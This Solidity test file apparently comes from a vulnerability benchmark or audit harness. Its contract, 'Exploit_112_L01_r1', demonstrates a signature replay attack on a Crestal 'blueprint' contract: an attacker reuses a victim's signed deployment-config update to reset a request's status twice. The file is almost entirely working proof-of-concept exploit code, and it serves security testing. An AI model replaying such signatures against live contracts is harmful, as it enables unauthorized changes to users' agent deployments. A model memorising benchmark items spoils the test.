// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_112_L01_r1 is ExhibitHarness {
    uint256 constant ALICE_PK = 0xA11CE;
    address constant WORKER = address(0x4d6585D89F889F29f77fd7Dd71864269BA1B31df);
    bytes32 constant PROJECT_ID = bytes32(uint256(0x1234));
    string constant PROPOSAL = "proposal";
    string constant SERVER = "app.crestal.network";
    string constant CONFIG = "config-v1";
    string constant PROOF = "proof";

    function exploit() internal override {
        address alice = vm.addr(ALICE_PK);
        address bob = address(0xB0B);

        _victim(alice);
        _attacker(bob);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));

        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);
        _impact("cond_admin_action", 1);

        _setupPayment();
        bytes32 requestID = _createAgentAndProof(alice);
        bytes memory sig = _signConfig();
        _replayTwice(requestID, sig, bob);
    }

    function _setupPayment() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 0);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), 0);
    }

    function _createAgentAndProof(address alice) private returns (bytes32 requestID) {
        vm.prank(alice);
        requestID = blueprint.createAgentWithToken(
            PROJECT_ID, PROPOSAL, WORKER, SERVER, address(mockToken)
        );

        vm.prank(WORKER);
        blueprint.submitProofOfDeployment(PROJECT_ID, requestID, PROOF);

        assertEq(_status(requestID), 5, "not GeneratedProof");
    }

    function _signConfig() private view returns (bytes memory) {
        bytes32 digest = blueprint.getRequestDeploymentDigest(PROJECT_ID, CONFIG, SERVER);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(ALICE_PK, digest);
        return abi.encodePacked(r, s, v);
    }

    function _replayTwice(bytes32 requestID, bytes memory sig, address bob) private {
        bytes memory data = abi.encodeWithSelector(
            blueprint.updateWorkerDeploymentConfigWithSig.selector,
            address(mockToken),
            PROJECT_ID,
            requestID,
            CONFIG,
            sig
        );

        bool ok = _bypass("replayUpdateConfig", address(blueprint), data);
        assertTrue(ok, "first replay failed");
        assertEq(_status(requestID), 2, "status not reset to Pickup");

        vm.prank(bob);
        blueprint.updateWorkerDeploymentConfigWithSig(
            address(mockToken), PROJECT_ID, requestID, CONFIG, sig
        );
        assertEq(_status(requestID), 2, "second replay did not succeed");
    }

    function _status(bytes32 requestID) private view returns (uint8) {
        (bool ok, bytes memory ret) = address(blueprint).staticcall(
            abi.encodeWithSignature("requestDeploymentStatus(bytes32)", requestID)
        );
        require(ok, "status call failed");
        (uint8 status, ) = abi.decode(ret, (uint8, address));
        return status;
    }
}
